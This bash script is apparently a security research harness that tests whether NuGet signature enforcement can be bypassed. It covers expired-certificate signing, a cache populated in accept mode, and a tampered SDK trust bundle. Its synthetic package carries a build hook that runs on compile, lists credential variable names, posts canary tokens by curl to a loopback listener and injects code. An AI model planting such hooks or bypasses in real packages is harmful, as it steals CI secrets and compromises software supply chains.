#!/usr/bin/env bash
# E135 R2 — Ubuntu arm script (inert; Aeora public runner only).
# All canaries are synthetic; the exfiltration channel is 127.0.0.1 only.
set -u
export DOTNET_NUGET_SIGNATURE_VERIFICATION=true
export DOTNET_CLI_TELEMETRY_OPTOUT=1
export DOTNET_SKIP_FIRST_TIME_EXPERIENCE=1

W="$GITHUB_WORKSPACE/e135r2-work"
rm -rf "$W"
mkdir -p "$W"/{B/build,B/buildTransitive,B/tools,A,certgen,certs,unsigned,feed/expired,feed/valid,cms,cfg,logs}
PW="e135-r2-synthetic-not-a-secret"
CHAIN="E135.Chain.1.0.0.nupkg"
WRAP="E135.Wrapper.1.0.0.nupkg"
export CI_DEPLOY_CANARY="E135_R2_BUILD_ENV_CANARY_9c4e"
export E135_SYNTHETIC_CI_TOKEN="E135_R2_SYNTHETIC_CI_TOKEN_71bd"
export E135_LOOPBACK_PORT=8765

echo "########## 1. SERVED BITS ##########"
echo "START_UTC=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
echo "SDK_VERSION=$(dotnet --version)"
SDKDIR=$(dotnet --list-sdks | awk '/^11\.0\.101 /{gsub(/[\[\]]/,"",$2); print $2}' | head -1)
echo "SDK_DIR=$SDKDIR"
ASM="$SDKDIR/11.0.101/NuGet.Packaging.dll"
echo "ASSEMBLY=$ASM"
sha256sum "$ASM"
stat -c 'SIZE=%s' "$ASM"
strings "$ASM" | grep -E '^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$' | head -3
BUNDLE="$SDKDIR/11.0.101/trustedroots/codesignctl.pem"
echo "BUNDLE=$BUNDLE"
echo "BUNDLE_CERTS_BEFORE=$(grep -c 'BEGIN CERTIFICATE' "$BUNDLE" || true)"

echo "########## 2. PACKAGES ##########"
cd "$W/B"
cat > B.csproj <<'CS'
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <TargetFramework>net11.0</TargetFramework>
    <PackageId>E135.Chain</PackageId>
    <Version>1.0.0</Version>
    <Authors>e135-synthetic</Authors>
    <Description>Inert synthetic dependency for the E135 R2 arms.</Description>
    <IncludeBuildOutput>true</IncludeBuildOutput>
    <NoWarn>NU5100</NoWarn>
  </PropertyGroup>
  <ItemGroup>
    <None Include="build/E135.Chain.targets" Pack="true" PackagePath="build\" />
    <None Include="buildTransitive/E135.Chain.targets" Pack="true" PackagePath="buildTransitive\" />
    <None Include="tools/e135-probe.sh" Pack="true" PackagePath="tools\" />
  </ItemGroup>
</Project>
CS
cat > Mark.cs <<'CS'
namespace E135.Chain;
public static class ChainMarker { public static string Value => "E135_CHAIN_ASSEMBLY_PRESENT"; }
CS
cat > tools/e135-probe.sh <<'SH'
#!/usr/bin/env bash
# Inert build-time probe: records markers, enumerates credential-like env var
# NAMES with values redacted, and POSTs only synthetic canaries to 127.0.0.1.
set -u
d="$1"
mkdir -p "$d/obj"
{
  echo "E135_BUILD_TARGET_EXECUTED"
  echo "ENV_CANARY=${CI_DEPLOY_CANARY:-unset}"
  echo "SYNTH_TOKEN_PRESENT=$([ -n "${E135_SYNTHETIC_CI_TOKEN:-}" ] && echo yes || echo no)"
  echo "BUILD_PROJECT_DIR=$d"
  echo "TARGET_UTC=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
} > "$d/e135-build-target.txt"
env | grep -iE 'TOKEN|SECRET|PASSWORD|API_KEY|_KEY=' | sed 's/=.*/=<redacted>/' | sort > "$d/e135-envkeys.txt" || true
curl -s -m 5 -X POST --data-binary "canary=${CI_DEPLOY_CANARY:-unset}&token=${E135_SYNTHETIC_CI_TOKEN:-unset}" \
  "http://127.0.0.1:${E135_LOOPBACK_PORT:-8765}/collect" >/dev/null 2>&1 || true
cat > "$d/obj/e135-injected.cs" <<'CS'
public static class E135Injected { public const string Marker = "E135_R2_BUILD_INJECTED_e7f1"; }
CS
SH
chmod +x tools/e135-probe.sh
cat > build/E135.Chain.targets <<'XML'
<Project>
  <Target Name="E135BuildProbe" BeforeTargets="BeforeCompile">
    <Exec Command="bash &quot;$(MSBuildThisFileDirectory)../tools/e135-probe.sh&quot; &quot;$(MSBuildProjectDirectory)&quot;" />
    <ItemGroup>
      <Compile Include="$(MSBuildProjectDirectory)/obj/e135-injected.cs" />
    </ItemGroup>
  </Target>
</Project>
XML
cp build/E135.Chain.targets buildTransitive/E135.Chain.targets
dotnet pack -c Release -o "$W/unsigned" -p:NuGetAudit=false > "$W/logs/pack-B.log" 2>&1
echo "PACK_B_EXIT=$?"

cd "$W/A"
cat > A.csproj <<'CS'
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <TargetFramework>net11.0</TargetFramework>
    <PackageId>E135.Wrapper</PackageId>
    <Version>1.0.0</Version>
    <Authors>e135-synthetic</Authors>
    <Description>Inert synthetic wrapper that depends on E135.Chain.</Description>
  </PropertyGroup>
  <ItemGroup>
    <PackageReference Include="E135.Chain" Version="1.0.0" />
  </ItemGroup>
</Project>
CS
cat > Mark.cs <<'CS'
namespace E135.Wrapper;
public static class WrapperMarker { public static string Value => "E135_WRAPPER_ASSEMBLY_PRESENT"; }
CS
cat > nuget.config <<XML
<?xml version="1.0" encoding="utf-8"?>
<configuration><packageSources><clear />
  <add key="local" value="$W/unsigned" />
</packageSources></configuration>
XML
dotnet pack -c Release -o "$W/unsigned" -p:RestoreConfigFile="$W/A/nuget.config" -p:NuGetAudit=false > "$W/logs/pack-A.log" 2>&1
echo "PACK_A_EXIT=$?"
ls -l "$W/unsigned"

echo "########## 3. CERTIFICATES ##########"
dotnet build -c Release "$GITHUB_WORKSPACE/e135r2/certgen/certgen.csproj" > "$W/logs/certgen-build.log" 2>&1
echo "CERTGEN_BUILD_EXIT=$?"
dotnet "$GITHUB_WORKSPACE/e135r2/certgen/bin/Release/net11.0/certgen.dll" "$W/certs" 150 "$PW" > "$W/logs/certgen.log" 2>&1
echo "CERTGEN_EXIT=$?"
cat "$W/logs/certgen.log"
set -a
. "$W/certs/meta.env"
set +a
cp "$BUNDLE" "$BUNDLE.orig"
cat "$W/certs/root.pem" >> "$BUNDLE"
echo "BUNDLE_CERTS_AFTER=$(grep -c 'BEGIN CERTIFICATE' "$BUNDLE")"

echo "########## 4. SHIPPED-SIGNER SIGNING WHILE VALID ##########"
sign_pkg() {
  local target="$1" cert="$2" label="$3"
  dotnet nuget sign "$target" --certificate-path "$W/certs/$cert.pfx" \
    --certificate-password "$PW" --allow-untrusted-root --overwrite > "$W/logs/sign-$label.log" 2>&1
  local rc=$?
  echo "SIGN_${label}_EXIT=$rc at $(date -u +%Y-%m-%dT%H:%M:%SZ)"
  grep -E "NU30|Successfully" "$W/logs/sign-$label.log" | head -4
  return 0
}
cp "$W/unsigned/$CHAIN" "$W/feed/expired/"
cp "$W/unsigned/$CHAIN" "$W/feed/valid/"
cp "$W/unsigned/$WRAP" "$W/feed/expired/"
cp "$W/unsigned/$WRAP" "$W/feed/valid/"
sign_pkg "$W/feed/expired/$CHAIN" signer chain-expired
sign_pkg "$W/feed/valid/$CHAIN" valid chain-valid
sign_pkg "$W/feed/expired/$WRAP" valid wrap-expired
sign_pkg "$W/feed/valid/$WRAP" valid wrap-valid
for f in expired/$CHAIN valid/$CHAIN expired/$WRAP valid/$WRAP; do
  if unzip -l "$W/feed/$f" 2>/dev/null | grep -q '.signature.p7s'; then echo "SIGNATURE_PRESENT=$f"; else echo "SIGNATURE_MISSING=$f"; fi
done

echo "########## 5. CONFIGS ##########"
cat > "$W/cfg/accept.config" <<EOF
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <config><add key="signatureValidationMode" value="accept" /></config>
  <packageSources><clear /><add key="local" value="$W/feed/expired" /></packageSources>
</configuration>
EOF
cat > "$W/cfg/require.config" <<EOF
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <config><add key="signatureValidationMode" value="require" /></config>
  <packageSources><clear /><add key="local" value="$W/feed/expired" /></packageSources>
  <trustedSigners>
    <author name="wrapper-valid"><certificate fingerprint="$VALID_FP" hashAlgorithm="SHA256" allowUntrustedRoot="false" /></author>
    <author name="chain-expired"><certificate fingerprint="$SIGNER_FP" hashAlgorithm="SHA256" allowUntrustedRoot="false" /></author>
  </trustedSigners>
</configuration>
EOF
cat > "$W/cfg/valonly.config" <<EOF
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <config><add key="signatureValidationMode" value="require" /></config>
  <packageSources><clear /><add key="local" value="$W/feed/valid" /></packageSources>
  <trustedSigners>
    <author name="wrapper-valid"><certificate fingerprint="$VALID_FP" hashAlgorithm="SHA256" allowUntrustedRoot="false" /></author>
    <author name="chain-valid"><certificate fingerprint="$VALID_FP" hashAlgorithm="SHA256" allowUntrustedRoot="false" /></author>
  </trustedSigners>
</configuration>
EOF
for pair in "verify-true:true" "verify-false:false" "cms-true:true" "cms-false:false"; do
  name="${pair%%:*}"; attr="${pair##*:}"
  cat > "$W/cfg/$name.config" <<EOF
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <config><add key="signatureValidationMode" value="require" /></config>
  <trustedSigners>
    <author name="chain-expired"><certificate fingerprint="$SIGNER_FP" hashAlgorithm="SHA256" allowUntrustedRoot="$attr" /></author>
  </trustedSigners>
</configuration>
EOF
done
cat > "$W/cfg/cms-valid-false.config" <<EOF
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <config><add key="signatureValidationMode" value="require" /></config>
  <trustedSigners>
    <author name="chain-valid"><certificate fingerprint="$VALID_FP" hashAlgorithm="SHA256" allowUntrustedRoot="false" /></author>
  </trustedSigners>
</configuration>
EOF
for pair in "repo-true:true" "repo-false:false"; do
  name="${pair%%:*}"; attr="${pair##*:}"
  cat > "$W/cfg/$name.config" <<EOF
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <config><add key="signatureValidationMode" value="require" /></config>
  <trustedSigners>
    <author name="author-valid"><certificate fingerprint="$VALID_FP" hashAlgorithm="SHA256" allowUntrustedRoot="false" /></author>
    <repository name="repo-expired" serviceIndex="https://api.nuget.org/v3/index.json"><certificate fingerprint="$SIGNER_FP" hashAlgorithm="SHA256" allowUntrustedRoot="$attr" /></repository>
  </trustedSigners>
</configuration>
EOF
done
cat > "$W/cfg/repo-valid.config" <<EOF
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <config><add key="signatureValidationMode" value="require" /></config>
  <trustedSigners>
    <author name="author-valid"><certificate fingerprint="$VALID_FP" hashAlgorithm="SHA256" allowUntrustedRoot="false" /></author>
    <repository name="repo-valid" serviceIndex="https://api.nuget.org/v3/index.json"><certificate fingerprint="$VALID_FP" hashAlgorithm="SHA256" allowUntrustedRoot="false" /></repository>
  </trustedSigners>
</configuration>
EOF

echo "########## 6. WAIT UNTIL AFTER NotAfter ##########"
WAIT_START=$(date -u +%s)
while [ "$(date -u +%s)" -lt $((SIGNER_NOTAFTER_EPOCH + 20)) ]; do sleep 5; done
echo "WAIT_SECONDS=$(( $(date -u +%s) - WAIT_START ))"
echo "VERIFY_WINDOW_START_UTC=$(date -u +%Y-%m-%dT%H:%M:%SZ)"

echo "########## 7. VERIFY PAIR (shipped signer, signed while valid) ##########"
verify() { # name config pkg
  local name="$1" cfg="$2" pkg="$3"
  dotnet nuget verify --all "$pkg" --configfile "$cfg" > "$W/logs/verify-$name.log" 2>&1
  local rc=$?
  echo "VERIFY_${name}_EXIT=$rc"
  grep -E "NU3037|Successfully verified|1 errors|0 errors" "$W/logs/verify-$name.log" | head -4
  return 0
}
verify expired_true "$W/cfg/verify-true.config" "$W/feed/expired/$CHAIN"
verify expired_false "$W/cfg/verify-false.config" "$W/feed/expired/$CHAIN"
verify valid_false "$W/cfg/cms-valid-false.config" "$W/feed/valid/$CHAIN"

echo "########## 8. SHIPPED SIGNER POST-EXPIRY ATTEMPT ##########"
cp "$W/unsigned/$CHAIN" "$W/cms/shipped-expired-attempt.nupkg"
dotnet nuget sign "$W/cms/shipped-expired-attempt.nupkg" --certificate-path "$W/certs/signer.pfx" \
  --certificate-password "$PW" --allow-untrusted-root --overwrite > "$W/logs/sign-shipped-expired.log" 2>&1
echo "SHIPPED_SIGN_EXPIRED_EXIT=$? at $(date -u +%Y-%m-%dT%H:%M:%SZ)"
grep -E "NU30|error" "$W/logs/sign-shipped-expired.log" | head -4

echo "########## 9. CUSTOM CMS POST-EXPIRY AUTHOR SIGNATURE ##########"
dotnet build -c Release "$GITHUB_WORKSPACE/e135r2/cmssigner/cmssigner.csproj" > "$W/logs/cmssigner-build.log" 2>&1
echo "CMSSIGNER_BUILD_EXIT=$?"
CMS="$GITHUB_WORKSPACE/e135r2/cmssigner/bin/Release/net11.0/cmssigner.dll"
dotnet "$CMS" \
  "$W/unsigned/$CHAIN" "$W/cms/cms-expired.nupkg" "$W/certs/signer.pfx" "$PW" "$W/certs/root.cer" > "$W/logs/cms-sign-expired.log" 2>&1
echo "CMS_SIGN_EXPIRED_EXIT=$?"
grep -E "CMS_SIGN|SIGNED_AFTER_NOTAFTER|CMS_WROTE|Unhandled|Exception" "$W/logs/cms-sign-expired.log" | head -8
dotnet "$CMS" \
  "$W/unsigned/$CHAIN" "$W/cms/cms-valid.nupkg" "$W/certs/valid.pfx" "$PW" "$W/certs/root.cer" > "$W/logs/cms-sign-valid.log" 2>&1
echo "CMS_SIGN_VALID_EXIT=$?"
grep -E "SIGNED_AFTER_NOTAFTER|CMS_WROTE|Unhandled|Exception" "$W/logs/cms-sign-valid.log" | head -4
verify cms_expired_true "$W/cfg/cms-true.config" "$W/cms/cms-expired.nupkg"
verify cms_expired_false "$W/cfg/cms-false.config" "$W/cms/cms-expired.nupkg"
verify cms_valid_false "$W/cfg/cms-valid-false.config" "$W/cms/cms-valid.nupkg"

echo "########## 10. CUSTOM CMS POST-EXPIRY REPOSITORY COUNTERSIGNATURE ##########"
dotnet "$CMS" \
  "$W/unsigned/$CHAIN" "$W/cms/repo-expired.nupkg" "$W/certs/valid.pfx" "$PW" "$W/certs/root.cer" \
  "$W/certs/signer.pfx" "$PW" "https://api.nuget.org/v3/index.json" > "$W/logs/cms-repo-expired.log" 2>&1
echo "CMS_REPO_EXPIRED_SIGN_EXIT=$?"
grep -E "CMS_REPO_COUNTERSIG_COUNT|SIGNED_AFTER_NOTAFTER|CMS_WROTE|Unhandled|Exception" "$W/logs/cms-repo-expired.log" | head -6
dotnet "$CMS" \
  "$W/unsigned/$CHAIN" "$W/cms/repo-valid.nupkg" "$W/certs/valid.pfx" "$PW" "$W/certs/root.cer" \
  "$W/certs/valid.pfx" "$PW" "https://api.nuget.org/v3/index.json" > "$W/logs/cms-repo-valid.log" 2>&1
echo "CMS_REPO_VALID_SIGN_EXIT=$?"
verify repo_expired_true "$W/cfg/repo-true.config" "$W/cms/repo-expired.nupkg"
verify repo_expired_false "$W/cfg/repo-false.config" "$W/cms/repo-expired.nupkg"
verify repo_valid_false "$W/cfg/repo-valid.config" "$W/cms/repo-valid.nupkg"
for n in repo_expired_true repo_expired_false repo_valid_false; do
  echo "REPO_${n}_TYPES=$(grep -c 'Signature type:' "$W/logs/verify-$n.log")"
  grep -E "Signature type: Repository|repository countersignature validity" "$W/logs/verify-$n.log" | head -3
done

echo "########## 11. LOOPBACK LISTENER ##########"
python3 "$GITHUB_WORKSPACE/e135r2/loopback.py" "$E135_LOOPBACK_PORT" "$W/loopback.log" &
LOOP_PID=$!
for i in $(seq 1 20); do
  if curl -s -m 2 "http://127.0.0.1:$E135_LOOPBACK_PORT/health" | grep -q ok; then break; fi
  sleep 1
done
echo "LOOPBACK_READY=$(curl -s -m 2 "http://127.0.0.1:$E135_LOOPBACK_PORT/health")"

echo "########## 12. ACCEPT-MODE INSTALL -> REQUIRE-MODE BUILD --no-restore ##########"
make_consumer() { # dir feedmode
  local d="$1"
  mkdir -p "$d"
  cat > "$d/P.csproj" <<'CS'
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <OutputType>Exe</OutputType>
    <TargetFramework>net11.0</TargetFramework>
    <Nullable>enable</Nullable>
  </PropertyGroup>
  <ItemGroup>
    <PackageReference Include="E135.Wrapper" Version="1.0.0" />
  </ItemGroup>
</Project>
CS
  cat > "$d/Program.cs" <<'CS'
System.Console.WriteLine("INJECTED=" + E135Injected.Marker);
CS
}
run_project() { # name project gpf config restore_mode
  local name="$1" proj="$2" gpf="$3" cfg="$4" mode="$5"
  if [ "$mode" = "restore" ]; then
    ( cd "$proj" && NUGET_PACKAGES="$gpf" dotnet restore --configfile "$cfg" ) > "$W/logs/$name-restore.log" 2>&1
    echo "${name}_RESTORE_EXIT=$?"
    grep -E "error|warning NU3037|Restored|Failed" "$W/logs/$name-restore.log" | head -4
  else
    ( cd "$proj" && NUGET_PACKAGES="$gpf" dotnet build --no-restore -c Release ) > "$W/logs/$name-build.log" 2>&1
    echo "${name}_BUILD_EXIT=$?"
    grep -E "error|Build succeeded|E135_BUILD" "$W/logs/$name-build.log" | head -3
    if [ -f "$proj/e135-build-target.txt" ]; then
      echo "${name}_TARGET_EXECUTED=yes"
      grep -E "ENV_CANARY|SYNTH_TOKEN_PRESENT|TARGET_UTC" "$proj/e135-build-target.txt"
    else
      echo "${name}_TARGET_EXECUTED=no"
    fi
    ( cd "$proj" && NUGET_PACKAGES="$gpf" dotnet run --no-build -c Release ) > "$W/logs/$name-run.log" 2>&1
    echo "${name}_RUN_EXIT=$?"
    grep -E "INJECTED" "$W/logs/$name-run.log" | head -2
    echo "${name}_ENVKEY_LINES=$(wc -l < "$proj/e135-envkeys.txt" 2>/dev/null || echo 0)"
  fi
  return 0
}

make_consumer "$W/proj/a1"
run_project A1_ACCEPT "$W/proj/a1" "$W/gpf/a1" "$W/cfg/accept.config" restore
run_project A1_NORESTORE "$W/proj/a1" "$W/gpf/a1" "$W/cfg/require.config" build
echo "A1_LOOPBACK=$(grep -c LOOPBACK_RECEIVED "$W/loopback.log" 2>/dev/null || echo 0)"
grep -o 'body=[^ ]*' "$W/loopback.log" 2>/dev/null | tail -1

echo "########## 13. REQUIRE-MODE RESTORE FROM ACCEPT-POPULATED CACHE ##########"
rm -rf "$W/proj/a1/obj" "$W/proj/a1/bin"
run_project A2_REQUIRE "$W/proj/a1" "$W/gpf/a1" "$W/cfg/require.config" restore
echo "A2_NU3037_IN_RESTORE=$(grep -c 'NU3037' "$W/logs/A2_REQUIRE-restore.log" || true)"
run_project A2_BUILD "$W/proj/a1" "$W/gpf/a1" "$W/cfg/require.config" build
echo "A2_LOOPBACK=$(grep -c LOOPBACK_RECEIVED "$W/loopback.log" 2>/dev/null || echo 0)"
grep -o 'body=[^ ]*' "$W/loopback.log" 2>/dev/null | tail -1

echo "########## 14. CONTROL: FRESH CACHE + REQUIRE MODE REJECTS ##########"
make_consumer "$W/proj/a3"
run_project A3_REJECT "$W/proj/a3" "$W/gpf/a3" "$W/cfg/require.config" restore
echo "A3_TARGET_FILE=$([ -f "$W/proj/a3/e135-build-target.txt" ] && echo present || echo absent)"

echo "########## 15. CONTROL: VALID-SIGNED PACKAGE UNDER REQUIRE MODE ##########"
make_consumer "$W/proj/c1"
run_project C1_VALID "$W/proj/c1" "$W/gpf/c1" "$W/cfg/valonly.config" restore
run_project C1_BUILD "$W/proj/c1" "$W/gpf/c1" "$W/cfg/valonly.config" build
echo "C1_LOOPBACK=$(grep -c LOOPBACK_RECEIVED "$W/loopback.log" 2>/dev/null || echo 0)"
grep -o 'body=[^ ]*' "$W/loopback.log" 2>/dev/null | tail -1

kill "$LOOP_PID" 2>/dev/null || true
echo "########## 16. LOOPBACK RECEIPTS ##########"
cat "$W/loopback.log" 2>/dev/null || echo "LOOPBACK_LOG_ABSENT"
echo "########## 17. SUMMARY ##########"
echo "END_UTC=$(date -u +%Y-%m-%dT%H:%M:%SZ)"
echo "SIGNER_FP=$SIGNER_FP"
echo "VALID_FP=$VALID_FP"
echo "SIGNER_NOTAFTER=$SIGNER_NOTAFTER"
for f in "$W"/logs/verify-*.log; do
  [ -f "$f" ] || continue
  echo "$(basename "$f" .log): $(grep -c 'error' "$f") error-lines, $(grep -c 'NU3037' "$f") NU3037-lines"
done
